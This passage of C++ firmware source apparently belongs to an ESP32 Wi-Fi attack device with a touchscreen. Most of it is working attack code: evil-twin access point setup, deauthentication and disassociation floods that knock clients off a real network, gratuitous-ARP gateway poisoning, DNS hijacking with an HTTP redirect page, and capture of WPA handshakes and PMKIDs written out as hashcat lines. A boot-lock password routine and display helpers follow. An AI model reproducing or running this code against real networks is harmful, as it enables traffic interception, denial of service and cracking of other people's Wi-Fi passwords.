  if (!nav && strstr(buf, "Sec-Fetch-Dest: document")) nav = true;
  else if (!nav && !strstr(buf, "Sec-Fetch-Dest:") &&
           (strstr(buf, "text/html") || !strcmp(path, "/"))) nav = true;
  if (mitRedirect && !nav) {
    int pr = mitPassthrough(c, host, path);
    if (pr <= 0) mitSendObj(c, 204, "text/plain", (char*)"", 0);
    c.stop();
    return;
  }
  if (mitRedirect) {
    mitNavN++;
    if (mitProxyGet(c, mitTarget) > 0) { c.stop(); return; }
    char body[460];
    int bl = snprintf(body, sizeof(body),
                      "<!doctype html><meta name=viewport content='width=device-width'>"
                      "<body style='font:16px system-ui;background:#0b1020;color:#e8ecf5;padding:24px'>"
                      "<h2 style='color:#5b9bd5;margin:0 0 8px'>CYD 已接管网络</h2>"
                      "<p style='color:#8a93a6'>设定页面加载超时（目标可能是 HTTPS 或太慢）。</p>"
                      "<p><a style='color:#7ec0ff' href='%s'>手动打开设定站点</a></p>"
                      "<p style='color:#5a6274;font:13px ui-monospace'>请求: %s%s</p></body>",
                      mitTarget, host, path);
    char hdr[160];
    int hl = snprintf(hdr, sizeof(hdr),
                      "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n"
                      "Content-Length: %d\r\nConnection: close\r\n\r\n", bl);
    c.write((const uint8_t*)hdr, hl);
    c.write((const uint8_t*)body, bl);
  } else {
    char body[1400];
    int bl = snprintf(body, sizeof(body),
                      "<!doctype html><meta name=viewport content='width=device-width'>"
                      "<body style='font:15px system-ui;background:#0b1020;color:#e8ecf5;padding:22px'>"
                      "<h2 style='color:#5b9bd5;margin:0 0 4px'>CYD 已记录网络请求</h2>"
                      "<p style='color:#8a93a6;margin:0 0 12px'>观察模式：只记录，不改写网址</p>"
                      "<div style='font:13px ui-monospace;background:#131a2e;padding:12px;border-radius:10px;line-height:1.7'>");
    for (int i = 0; i < mitCount && i < 10; i++) {
      const char* e = mitLogAt(i);
      if (!e || !e[0]) continue;
      if (bl > (int)sizeof(body) - 160) break;
      bl += snprintf(body + bl, sizeof(body) - bl, "%d. %s<br>", i + 1, e);
    }
    if (bl < (int)sizeof(body) - 160)
      bl += snprintf(body + bl, sizeof(body) - bl,
                     "</div><p style='color:#8a93a6'>当前请求：%s%s</p></body>", host, path);
    char hdr[160];
    int hl = snprintf(hdr, sizeof(hdr),
                      "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: %d\r\nConnection: close\r\n\r\n", bl);
    c.write((const uint8_t*)hdr, hl);
    c.write((const uint8_t*)body, bl);
  }
  delay(20);
  c.stop();
}

// ---- force clients off the real AP so they land on our twin -----------------
// Real deauth works on this build (libnet80211.a is binary patched, see
// tools/patch_net80211.py). Frames are unicast to the client MACs we sniff, so
// our own STA link to the same AP survives and can still proxy pages.
static bool     mitKickOn = false;
static bool     mitSniffing = false;
static uint32_t mitBurstAt = 0, mitBurstEnd = 0;
static uint8_t  mitKbssid[6] = {0};
static uint8_t  mitKcl[8][6];
static int      mitKclN = 0;
static uint32_t mitKickAt = 0, mitKickCnt = 0, mitRoamLog = 0, mitBcAt = 0, mitBcN = 0;

static void mitTrack(const uint8_t* m) {
  if (macZero(m) || macBcast(m) || (m[0] & 1)) return;
  if (macEq(m, mitKbssid) || macEq(m, ownMac)) return;
  uint8_t apm[6];
  esp_wifi_get_mac(WIFI_IF_AP, apm);
  if (macEq(m, apm)) return;
  for (int i = 0; i < mitKclN; i++) if (macEq(mitKcl[i], m)) return;
  if (mitKclN < 8) { memcpy(mitKcl[mitKclN], m, 6); mitKclN++; }
}

static void mitSniff(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  if (!p) return;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24) return;
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  const uint8_t* a1 = f + 4;
  const uint8_t* a2 = f + 10;
  if (macEq(a2, mitKbssid)) mitTrack(a1);
  else if (macEq(a1, mitKbssid)) mitTrack(a2);
}

// Promiscuous mode suppresses our own soft-AP beacons, so sniffing is done in
// short bursts: learn the clients of the real AP, then kick them with unicast
// deauth while the radio is back in normal (beaconing) mode.
static void mitBurstTick() {
  if (!mitActive) return;
  if (WiFi.softAPgetStationNum() == 0 && mitSniffing) {   // keep beacons on while hunting
    esp_wifi_set_promiscuous(false);
    mitSniffing = false;
    return;
  }
  uint32_t now = millis();
  if (!mitSniffing) {
    if (now - mitBurstAt >= 10000) {
      wifi_promiscuous_filter_t flt;
      flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
      esp_wifi_set_promiscuous_filter(&flt);
      esp_wifi_set_promiscuous_rx_cb(mitSniff);
      esp_wifi_set_promiscuous(true);
      mitSniffing = true;
      mitBurstEnd = now + 1500;
      mitBurstAt = now;
    }
  } else if ((int32_t)(now - mitBurstEnd) >= 0) {
    esp_wifi_set_promiscuous(false);
    mitSniffing = false;
  }
}

static void mitKickTick() {
  if (!mitKickOn || !mitActive) return;
  uint32_t now = millis();
  if (now - mitKickAt < 250) return;
  mitKickAt = now;
  static const uint16_t rs[3] = {7, 3, 1};
  uint16_t r = rs[(mitKickCnt / 4) % 3];
  wifi_sta_list_t st;
  memset(&st, 0, sizeof(st));
  bool haveList = (esp_wifi_ap_get_sta_list(&st) == ESP_OK);
  if (WiFi.softAPgetStationNum() == 0 && !mitSsidOv[0]) {
    // Nobody picked our twin yet: make the real AP unusable so clients rescan and
    // find us (our beacons stay on - promiscuous is off in this phase). This also
    // drops our own STA link, which does not matter while nobody is being served.
    static const uint8_t bc[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    uint32_t phase = now % 12000;
    if (phase < 6000 && now - mitBcAt >= 80) {     // 6s kick / 6s quiet so clients can join
      mitBcAt = now;
      sendDeauth(bc, mitKbssid, mitKbssid, 7);
      if ((mitBcN & 3) == 0) sendDisassoc(bc, mitKbssid, mitKbssid, 7);
      mitBcN++;
    }
    return;
  }
  if (!haveList || st.num == 0) return;     // cannot tell our own clients apart: never kick blind
  for (int i = 0; i < mitKclN && i < 8; i++) {
    bool ours = false;                       // already on our twin AP: never kick those
    for (int k = 0; haveList && k < st.num && k < 8; k++)
      if (macEq(mitKcl[i], st.sta[k].mac)) { ours = true; break; }
    if (ours) continue;
    sendDeauth(mitKcl[i], mitKbssid, mitKbssid, r);
    if (i & 1) sendDisassoc(mitKcl[i], mitKbssid, mitKbssid, r);
    mitKickCnt++;
  }
  if (now - mitRoamLog > 5000) {
    mitRoamLog = now;
    Serial.printf("[mit] roam clients=%d kick=%lu sta=%d staip=%s\n", mitKclN,
                  (unsigned long)mitKickCnt, (int)WiFi.status(),
                  WiFi.localIP().toString().c_str());
  }
}

static bool mitStart(const ApInfo& ap, const char* pass) {
  WiFi.mode(WIFI_AP_STA);
  WiFi.begin(ap.ssid, pass);
  uint32_t t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 15000) delay(100);
  bool up = (WiFi.status() == WL_CONNECTED);
  Serial.printf("[mit] sta=%d ip=%s ch=%d\n", (int)up, WiFi.localIP().toString().c_str(), ap.ch);
  if (!up) { WiFi.mode(WIFI_STA); return false; }
  WiFi.setSleep(false);
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  const char* apSsid = mitSsidOv[0] ? mitSsidOv : ap.ssid;
  // clients get an isolated subnet owned by this board (192.168.4.0/24):
  // no address clash with the upstream LAN, gateway and DNS both point at us
  relMask = 0x00FFFFFF;
  relApIp = 0xC0A80401;                                 // 192.168.4.1
  relGwIp = relApIp;
  relMyIp = ip4get((const uint8_t*)&WiFi.localIP()[0]);
  WiFi.softAPConfig(IPAddress(B0(relApIp), B1(relApIp), B2(relApIp), B3(relApIp)),
                    IPAddress(B0(relApIp), B1(relApIp), B2(relApIp), B3(relApIp)),
                    IPAddress(255, 255, 255, 0));
  bool ok = WiFi.softAP(apSsid, pass, ap.ch, 0, 8);
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  snprintf(gwSsid, sizeof(gwSsid), "%s", apSsid);
  Serial.printf("[mit] ap=%d ssid=%s ip=%s ch=%d\n", (int)ok, apSsid,
                WiFi.softAPIP().toString().c_str(), WiFi.channel());
  if (!ok) { WiFi.disconnect(); WiFi.mode(WIFI_STA); return false; }
  WiFi.macAddress(ownMac);
  {   // clear any BSSID clone left in NVS: AP interface must run on our own MAC
    uint8_t cur[6], want[6];
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    memcpy(want, ownMac, 6); want[5] |= 1;
    if (memcmp(cur, want, 6)) {
      esp_wifi_set_mac(WIFI_IF_AP, want);
      delay(60);
      Serial.printf("[mit] apmac reset %02X:%02X:%02X:%02X:%02X:%02X -> ", cur[0],cur[1],cur[2],cur[3],cur[4],cur[5]);
      esp_wifi_get_mac(WIFI_IF_AP, cur);
      Serial.printf("%02X:%02X:%02X:%02X:%02X:%02X\n", cur[0],cur[1],cur[2],cur[3],cur[4],cur[5]);
    }
  }
  memcpy(mitKbssid, ap.bssid, 6);
  mitKclN = 0; mitKickCnt = 0; mitKickAt = 0;
  {
    wifi_promiscuous_filter_t flt;
    flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&flt);
    esp_wifi_set_promiscuous_rx_cb(mitSniff);
    esp_wifi_set_promiscuous(true);
  }
  mitKickOn = true;    // kick clients off the real AP so they land on our twin (U toggles)
  mitSniffing = true;                    // first 2s: seed the client list
  mitBurstAt = millis();
  mitBurstEnd = millis() + 2000;
  Serial.printf("[mit] roam on bssid=%02X:%02X:%02X:%02X:%02X:%02X ch=%d\n",
                ap.bssid[0], ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5],
                (int)ap.ch);
  dhcpSrv.begin(67);
  dnsSrv.begin(53);
  mitHttp.begin(80, 1);
  if (!(bool)mitHttp) { delay(50); mitHttp.begin(80, 1); }
  mitHttp.setNoDelay(true);
  Serial.printf("[mit] srv=%d sockfd-ok=%d\n", (int)(bool)mitHttp, 1);
  mitDnsN = mitHttpN = 0;
  mitHead = mitCount = 0;
  loadSites();
  if (siteCount > 0) { mitRedirect = true; if (siteUrl[0][0]) snprintf(mitTarget, sizeof(mitTarget), "%s", siteUrl[0]); }
  Serial.printf("[mit] redirect=%d target=%s sites=%d\n", (int)mitRedirect, mitTarget, siteCount);
  esp_wifi_get_mac(WIFI_IF_STA, relStaMac);
  esp_wifi_get_mac(WIFI_IF_AP, relApMac);
  relHostN = 0; relFwd = relBack = relDrop = relDhcpN = 0;
  memcpy(relGwMac, ap.bssid, 6); relGwMacOk = true;
  // NOTE: 802.11 frames seen through promiscuous mode are encrypted on this
  // hardware, so a MAC-translation bridge cannot work. Transparent routing is
  // done at application layer instead (DNS + HTTP proxy below).
  Serial.printf("[rel] up sta=%02x%02x%02x ap=%02x%02x%02x apip=%u.%u.%u.%u gw=%u.%u.%u.%u\n",
                relStaMac[0], relStaMac[1], relStaMac[2], relApMac[0], relApMac[1], relApMac[2],
                (unsigned)B0(relApIp), (unsigned)B1(relApIp), (unsigned)B2(relApIp), (unsigned)B3(relApIp),
                (unsigned)B0(relGwIp), (unsigned)B1(relGwIp), (unsigned)B2(relGwIp), (unsigned)B3(relGwIp));
  mitActive = true;
  return true;
}

static void mitStop() {
  mitActive = false;
  mitKickOn = false;
  esp_wifi_set_promiscuous(false);
  mitHttp.stop();
  dnsSrv.stop();
  dhcpSrv.stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
}

static bool mitPoisonOn = false;   // opt-in: kills the whole upstream LAN's gateway path
static uint32_t mitPsnAt = 0, mitPsnN = 0;

// While the twin AP is up, the upstream LAN must stop being a usable path:
// otherwise a dual-homed client (Ethernet + Wi-Fi) keeps resolving DNS through
// the real router and never sees our portal. Gratuitous ARP makes every host on
// the LAN believe the gateway lives at our STA MAC, so their traffic lands here.
static void mitPoisonTick() {
  if (!mitActive || !mitPoisonOn) return;
  uint32_t now = millis();
  if (now - mitPsnAt < 400) return;
  mitPsnAt = now;
  uint32_t gw = ip4get((const uint8_t*)&WiFi.gatewayIP()[0]);
  if (!gw) return;
  static const uint8_t bc[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
  uint8_t f[42];
  memcpy(f, bc, 6);
  memcpy(f + 6, ownMac, 6);
  f[12] = 0x08; f[13] = 0x06;
  uint8_t* a = f + 14;
  a[0] = 0; a[1] = 1; a[2] = 0x08; a[3] = 0; a[4] = 6; a[5] = 4; a[6] = 0; a[7] = 2;
  memcpy(a + 8, ownMac, 6);
  memcpy(a + 14, &gw, 4);
  memcpy(a + 18, bc, 6);
  memcpy(a + 24, &gw, 4);
  if (esp_wifi_internal_tx(WIFI_IF_STA, f, sizeof(f)) == ESP_OK) mitPsnN++;
}

static void mitTick() {
  if (!mitActive) return;
  mitPoisonTick();
  int n = dhcpSrv.parsePacket();
  if (n > 240) {
    uint8_t buf[576];
    int rd = dhcpSrv.read(buf, sizeof(buf));
    if (rd > 0) {
      int opt = 240;
      uint8_t mt = 0;
      while (opt + 1 < rd && buf[opt] != 255) {
        int id = buf[opt], ln = buf[opt + 1];
        if (id == 53 && ln == 1) mt = buf[opt + 2];
        opt += 2 + ln;
      }
      Serial.printf("[mit] dhcp rx len=%d mt=%d\n", rd, (int)mt);
      if (mt == 1) mitDhcp(buf, rd, 2);
      else if (mt == 3) mitDhcp(buf, rd, 5);
    }
  }
  n = dnsSrv.parsePacket();
  if (n > 12) {
    IPAddress rip = dnsSrv.remoteIP();
    uint16_t rport = dnsSrv.remotePort();
    uint8_t rb[4] = {rip[0], rip[1], rip[2], rip[3]};
    uint32_t cip = ip4get(rb);
    uint8_t* cm = relMacFor(cip);
    uint8_t buf[512];
    int rd = dnsSrv.read(buf, sizeof(buf));
    if (rd > 12) {
      char host[44];
      dnsName(buf, rd, host, sizeof(host));
      if (host[0]) {
        mitLogPush(host, 0);
        mitDnsN++;
        Serial.printf("[mit] dns %s %s\n", host, mitRedirect ? "hijack" : "fwd");
      }
      if (mitRedirect) mitDnsAnswer(buf, rd, cm, cip, rport);
      else mitDnsForward(buf, rd, cm, cip, rport);
    }
  }
  mitHttpServe();
  mitBurstTick();
  mitKickTick();
  {
    static uint32_t tSt = 0;
    if (millis() - tSt > 5000) {
      tSt = millis();
      Serial.printf("[mit] stat dns=%lu http=%lu sniffed=%d apSta=%d kick=%lu bc=%lu roam=%d sniff=%d sta=%d\n",
                    (unsigned long)mitDnsN, (unsigned long)mitHttpN, mitKclN,
                    (int)WiFi.softAPgetStationNum(), (unsigned long)mitKickCnt,
                    (unsigned long)mitBcN, (int)mitKickOn, (int)mitSniffing, (int)WiFi.status());
      if (WiFi.status() != WL_CONNECTED) WiFi.reconnect();
    }
  }
  relTick();
}

// ================================================================ capture
// Passive EAPOL/PMKID sniffer that writes hashcat hc22000 lines to the card.
#define CAP_PATH "/cyd/capture.hc22000"
#define CAP_SESS 8

static bool     capActive = false;
static uint8_t  capBssid_pub[6] = {0};
static char     capSsid[33] = "";
static uint8_t  capBssid[6] = {0};
static uint8_t  capCh = 1;
static uint32_t capEapol = 0, capHandshake = 0, capPmkid = 0, capLines = 0;
static uint32_t capLastStat = 0;

struct CapSess {
  uint8_t  sta[6];
  uint8_t  anonce[32];
  uint8_t  mic[16];
  uint16_t eapolLen;
  uint8_t  eapol[256];
  uint32_t replay;
  bool     haveM1, pmkidDone, hsDone;
};
static CapSess capSess[CAP_SESS];
static int capSessN = 0;

static void hexCat(char* out, const uint8_t* b, int n) {
  static const char* HEXD = "0123456789abcdef";
  for (int i = 0; i < n; i++) { out[i * 2] = HEXD[b[i] >> 4]; out[i * 2 + 1] = HEXD[b[i] & 15]; }
  out[n * 2] = 0;
}

static void macCat(char* out, const uint8_t* m) {
  sprintf(out, "%02x%02x%02x%02x%02x%02x", m[0], m[1], m[2], m[3], m[4], m[5]);
}

static void capAppend(const char* line) {
  if (!sdOk) { Serial.println("[cap] no sd, line only on serial"); return; }
  File f = SD.open(CAP_PATH, FILE_APPEND);
  if (!f) { Serial.println("[cap] open failed"); return; }
  f.print(line);
  f.print("\n");
  f.close();
  capLines++;
}

static CapSess* capSlot(const uint8_t* sta) {
  for (int i = 0; i < capSessN; i++)
    if (memcmp(capSess[i].sta, sta, 6) == 0) return &capSess[i];
  if (capSessN >= CAP_SESS) return nullptr;
  CapSess* s = &capSess[capSessN++];
  memset(s, 0, sizeof(*s));
  memcpy(s->sta, sta, 6);
  return s;
}

static void capSniff(const uint8_t* f, int len) {
  if (!capActive || len < 40) return;
  uint8_t fc0 = f[0], fc1 = f[1];
  if ((fc0 & 0x0C) != 0x08) return;                  // data frames only
  bool toDs = (fc1 & 0x01) != 0, fromDs = (fc1 & 0x02) != 0;
  if (toDs == fromDs) return;                        // skip IBSS / WDS
  const uint8_t* a1 = f + 4;
  const uint8_t* a2 = f + 10;
  const uint8_t* ap  = fromDs ? a2 : a1;
  const uint8_t* sta = fromDs ? a1 : a2;
  if (capBssid[0] || capBssid[1] || capBssid[2] || capBssid[3] || capBssid[4] || capBssid[5])
    if (memcmp(ap, capBssid, 6) != 0) return;
  int off = 24 + (((fc0 & 0x80) != 0) ? 2 : 0);      // QoS control
  if (len < off + 8 + 99) return;
  const uint8_t* llc = f + off;
  if (llc[0] != 0xAA || llc[1] != 0xAA || llc[6] != 0x88 || llc[7] != 0x8E) return;
  const uint8_t* e = llc + 8;
  int elen = len - off - 8;
  if (e[1] != 3) return;                             // EAPOL-Key
  capEapol++;
  uint16_t ki = ((uint16_t)e[5] << 8) | e[6];
  Serial.printf("[cap] eapol ki=%04X elen=%d fromDs=%d\n", (unsigned)ki, elen, (int)fromDs);
  bool ack = (ki & 0x0080) != 0;
  bool mic = (ki & 0x0100) != 0;
  const uint8_t* nonce = e + 17;
  CapSess* s = capSlot(sta);
  if (!s) return;

  char map[13], mast[13], ess[65];
  macCat(map, ap);
  macCat(mast, sta);
  hexCat(ess, (const uint8_t*)capSsid, (int)strlen(capSsid));

  if (ack && !mic) {                                 // M1: ANonce + optional PMKID
    if (!s->pmkidDone && !s->hsDone) {
      int kdLen = ((int)e[97] << 8) | e[98];
      int p = 99;
      while (kdLen > 1 && p + 2 <= 99 + kdLen && p + 2 <= elen) {
        int id = e[p], l = e[p + 1];
        if (id == 0xDD && l >= 20 && e[p + 2] == 0x00 && e[p + 3] == 0x0F &&
            e[p + 4] == 0xAC && e[p + 5] == 0x04) {
          char pm[33], ln[420];
          hexCat(pm, e + p + 6, 16);
          snprintf(ln, sizeof(ln), "WPA*01*%s*%s*%s*%s***", pm, map, mast, ess);
          capAppend(ln);
          capPmkid++;
          s->pmkidDone = true;
        }
        p += 2 + l;
        kdLen -= 2 + l;
      }
    }
    memcpy(s->anonce, nonce, 32);
    s->replay = ((uint32_t)e[9] << 24) | ((uint32_t)e[10] << 16) | ((uint32_t)e[11] << 8) | e[12];
    s->haveM1 = true;
    return;
  }

  if (!ack && mic && s->haveM1 && !s->hsDone) {      // M2: MIC + full EAPOL
    int total = 4 + (((int)e[2] << 8) | e[3]);
    if (total > (int)sizeof(s->eapol)) total = sizeof(s->eapol);
    if (total > elen) total = elen;
    memcpy(s->mic, e + 81, 16);
    memcpy(s->eapol, e, total);
    s->eapolLen = (uint16_t)total;
    if (s->eapolLen > 97) memset(s->eapol + 81, 0, 16);   // hashcat 22000: MIC inside EAPOL must be zeroed
    char mh[33], ah[65], eh[520], ln[768];
    hexCat(mh, s->mic, 16);
    hexCat(ah, s->anonce, 32);
    hexCat(eh, s->eapol, s->eapolLen);
    snprintf(ln, sizeof(ln), "WPA*02*%s*%s*%s*%s*%s*%s*00", mh, map, mast, ess, ah, eh);
    capAppend(ln);
    capHandshake++;
    s->hsDone = true;
  }
}

static void capStop();

static void capStart(const ApInfo& ap) {
  capStop();
  snprintf(capSsid, sizeof(capSsid), "%s", ap.ssid);
  memcpy(capBssid, ap.bssid, 6);
  capCh = ap.ch ? ap.ch : 1;
  capEapol = capHandshake = capPmkid = 0;
  capSessN = 0;
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, false);
  delay(80);
  esp_wifi_set_channel(capCh, WIFI_SECOND_CHAN_NONE);
  wifi_promiscuous_filter_t flt;
  memset(&flt, 0, sizeof(flt));
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(attackSniffer);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_ps(WIFI_PS_NONE);
  capActive = true;
  capLastStat = millis();
  capLines = 0;
  if (sdOk) { File tf = SD.open(CAP_PATH, FILE_WRITE); if (tf) tf.close(); }   // fresh file per session
  Serial.printf("[cap] on ssid=%s ch=%d bssid=%02X:%02X:%02X:%02X:%02X:%02X sd=%d file=%s\n",
                capSsid, (int)capCh, capBssid[0], capBssid[1], capBssid[2], capBssid[3],
                capBssid[4], capBssid[5], (int)sdOk, CAP_PATH);
}

static void capStartLab(const char* ssid, uint8_t ch) {
  capStop();
  snprintf(capSsid, sizeof(capSsid), "%s", ssid);
  WiFi.softAPmacAddress(capBssid_pub);
  memcpy(capBssid, capBssid_pub, 6);
  capCh = ch;
  capEapol = capHandshake = capPmkid = 0;
  capSessN = 0;
  esp_wifi_set_channel(capCh, WIFI_SECOND_CHAN_NONE);
  wifi_promiscuous_filter_t flt;
  memset(&flt, 0, sizeof(flt));
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(attackSniffer);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_ps(WIFI_PS_NONE);
  capActive = true;
  capLastStat = millis();
  Serial.printf("[cap] lab on ssid=%s ch=%d bssid=%02X:%02X:%02X:%02X:%02X:%02X\n",
                capSsid, (int)capCh, capBssid[0], capBssid[1], capBssid[2], capBssid[3],
                capBssid[4], capBssid[5]);
}

static void capStop() {
  if (!capActive) return;
  capActive = false;
  esp_wifi_set_promiscuous(false);
  Serial.printf("[cap] off eapol=%lu hs=%lu pmkid=%lu lines=%lu\n",
                (unsigned long)capEapol, (unsigned long)capHandshake,
                (unsigned long)capPmkid, (unsigned long)capLines);
}

static void capDump(int skip, int want) {
  if (!sdOk) { Serial.println("[cap] no sd"); return; }
  File f = SD.open(CAP_PATH, FILE_READ);
  if (!f) { Serial.println("[cap] no file"); return; }
  Serial.printf("[cap] file=%s size=%u\n", CAP_PATH, (unsigned)f.size());
  int seen = 0, shown = 0;
  while (f.available()) {
    String ln = f.readStringUntil('\n');
    ln.trim();
    if (ln.length() <= 4) continue;
    if (seen >= skip) {
      Serial.printf("[cap] L%d %s\n", seen, ln.c_str());
      shown++;
      if (shown >= want) break;
    }
    seen++;
  }
  f.close();
  Serial.printf("[cap] dump from=%d shown=%d total=%d\n", skip, shown, seen + shown);
}

static void capTick() {
  if (!capActive) return;
  if (millis() - capLastStat < 2500) return;
  capLastStat = millis();
  Serial.printf("[cap] eapol=%lu hs=%lu pmkid=%lu lines=%lu ch=%d\n",
                (unsigned long)capEapol, (unsigned long)capHandshake,
                (unsigned long)capPmkid, (unsigned long)capLines, (int)capCh);
}

// ============================================================ boot lock
// The boot password never leaves the board in clear form: only a random
// 16-byte salt plus a 32-byte digest live in NVS, where
//   digest = SHA-256(salt, digest, password)  repeated LOCK_ROUNDS times.
// Accepted characters: A-Z a-z 0-9 and '-'.
#define LOCK_SALT_N   16
#define LOCK_HASH_N   32
#define LOCK_ROUNDS   2048
#define LOCK_MIN_LEN  4

static uint8_t  lockSalt[LOCK_SALT_N];
static uint8_t  lockDig[LOCK_HASH_N];
static bool     lockHas = false;
static int      lockMode = 0;      // 0 unlock, 1 first set, 2 verify old, 3 set new
static int      lockFails = 0;
static uint32_t lockWaitUntil = 0;

static void lockDigest(const char* pw, const uint8_t* salt, uint8_t out[LOCK_HASH_N]) {
  mbedtls_sha256_context c;
  size_t n = strlen(pw);
  memset(out, 0x5A, LOCK_HASH_N);
  for (int i = 0; i < LOCK_ROUNDS; i++) {
    mbedtls_sha256_init(&c);
    mbedtls_sha256_starts_ret(&c, 0);
    mbedtls_sha256_update_ret(&c, salt, LOCK_SALT_N);
    mbedtls_sha256_update_ret(&c, out, LOCK_HASH_N);
    mbedtls_sha256_update_ret(&c, (const uint8_t*)pw, n);
    mbedtls_sha256_finish_ret(&c, out);
    mbedtls_sha256_free(&c);
  }
}

static void lockLoad() {
  lockHas = (prefs.getBytesLength("lkh") == LOCK_HASH_N) &&
            (prefs.getBytesLength("lks") == LOCK_SALT_N);
  if (lockHas) {
    prefs.getBytes("lks", lockSalt, LOCK_SALT_N);
    prefs.getBytes("lkh", lockDig,  LOCK_HASH_N);
  }
  Serial.printf("[lock] set=%d\n", (int)lockHas);
}

static void lockStore(const char* pw) {
  for (int i = 0; i < LOCK_SALT_N; i++) lockSalt[i] = (uint8_t)(esp_random() & 0xFF);
  lockDigest(pw, lockSalt, lockDig);
  prefs.putBytes("lks", lockSalt, LOCK_SALT_N);
  prefs.putBytes("lkh", lockDig,  LOCK_HASH_N);
  lockHas = true;
  Serial.println("[lock] password stored");
}

static bool lockCheck(const char* pw) {
  if (!lockHas) return false;
  uint8_t d[LOCK_HASH_N];
  lockDigest(pw, lockSalt, d);
  uint8_t x = 0;
  for (int i = 0; i < LOCK_HASH_N; i++) x |= (uint8_t)(d[i] ^ lockDig[i]);
  return x == 0;
}

static void lockClear() {
  prefs.remove("lkh");
  prefs.remove("lks");
  lockHas = false; lockFails = 0; lockWaitUntil = 0; lockMode = 1;
  Serial.println("[lock] cleared");
}

static bool lockCharOk(char c) {
  return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') ||
         (c >= 'A' && c <= 'Z') || c == '-';
}

// ==================================================================== UI
enum Screen {
  SC_CAL, SC_WELCOME, SC_LOCK, SC_HOME, SC_ATTACK, SC_APLIST, SC_RUN1,
  SC_PASS, SC_RUN2, SC_RUN3, SC_SITES
};

static Screen screen = SC_WELCOME;
static bool  attackIsDeauth = true;
static int   atkMode = 0;   // 0 = ARP poison, 1 = capture, 2 = MITM redirect
static int   tapX = -1, tapY = -1;
static int   listTop = 0;
static char  passBuf[64] = "";
static bool  passShift = false;
static char  toastMsg[48] = "";
static uint32_t toastUntil = 0;

static void toast(const char* m) {
  snprintf(toastMsg, sizeof(toastMsg), "%s", m);
  toastUntil = millis() + 1600;
}

// --------------------------------------------------------------- style
static void scrimTop(int h, uint8_t a0) {
  for (int i = 0; i < h; i++) {
    int a = (int)a0 - i * (int)a0 / h;
    tft.drawFastHLine(0, i, W, blend565(C_BLACK, RGB565(6, 8, 14), (uint8_t)a));
  }
}

static void scrimBottom(int h, uint8_t a0) {
  for (int i = 0; i < h; i++) {
    int a = (int)a0 - (h - i) * (int)a0 / h;
    tft.drawFastHLine(0, H - h + i, W, blend565(C_BLACK, RGB565(6, 8, 14), (uint8_t)a));
  }
}

static void card(int x, int y, int w, int h, int r, uint16_t tint, uint8_t a, uint16_t border) {
  glassPanel(x, y, w, h, r, tint, a);
  if (border) tft.drawRoundRect(x, y, w, h, r, border);
}

static void drawTextBold(int x, int y, const char* s, uint16_t col) {
  drawText(x, y, s, col);
  drawText(x + 1, y, s, col);
}

static int bigIndex(char c) {
  if (c >= '0' && c <= '9') return c - '0';
  if (c == ':') return 10;
  if (c == '-') return 11;
  if (c >= 'A' && c <= 'Z') return 12 + (c - 'A');
  if (c >= 'a' && c <= 'z') return 12 + (c - 'a');
  return -1;
}

static int bigWidth(const char* s, const BigGlyph* g, int track) {
  int w = 0;
  for (const char* p = s; *p; p++) {
    int i = bigIndex(*p);
    w += (i < 0 ? 12 : g[i].w) + track;
  }
  return w > track ? w - track : 0;
}

// 1-bit numerals drawn as horizontal runs, bottom-aligned on the baseline
static int drawBig(int x, int y, const char* s, uint16_t col,
                   const BigGlyph* g, const uint64_t* bits, int maxH, int track) {
  TRACE(11);
  int cx = x;
  for (const char* p = s; *p; p++) {
    int i = bigIndex(*p);
    if (i < 0) { cx += 12; continue; }
    if (i >= BIG_GLYPH_COUNT) { cx += 12; continue; }
    const BigGlyph& bg = g[i];
    int oy = maxH - bg.h;
    for (int r = 0; r < bg.h; r++) {
      uint64_t row = bits[bg.off + r];
      int c = 0;
      while (c < bg.w) {
        if (row & (1ULL << (63 - c))) {
          int s0 = c;
          while (c < bg.w && (row & (1ULL << (63 - c)))) c++;
          tft.drawFastHLine(cx + s0, y + oy + r, c - s0, col);
        } else c++;
      }
    }
    cx += bg.w + track;
  }
  return cx - x - track;
}

// letter-spaced 8/16 px line, used for the small caps labels
static void drawTracked(int x, int y, const char* s, uint16_t col, int extra) {
  int cx = x;
  for (const char* p = s; *p; p++) {
    char one[2] = {*p, 0};
    drawText(cx, y, one, col);
    cx += textWidthOf(one) + extra;
  }
}

static void backChip(int y) {
  card(8, y, 34, 26, 9, C_CARD, 185, RGB565(34, 44, 62));
  drawText(16, y + 5, "<", C_TEXT);
}

static void stateChip() {
  const char* st = (deauthActive || gwActive) ? "RUNNING" : (wifiUp ? "READY" : "IDLE");
  uint16_t col = (deauthActive || gwActive) ? C_DANGER : C_DIM;
  int w = textWidthOf(st);
  tft.fillCircle(W - 18 - w, 13, 3, col);
  drawText(W - 8 - w, 6, st, col);
}

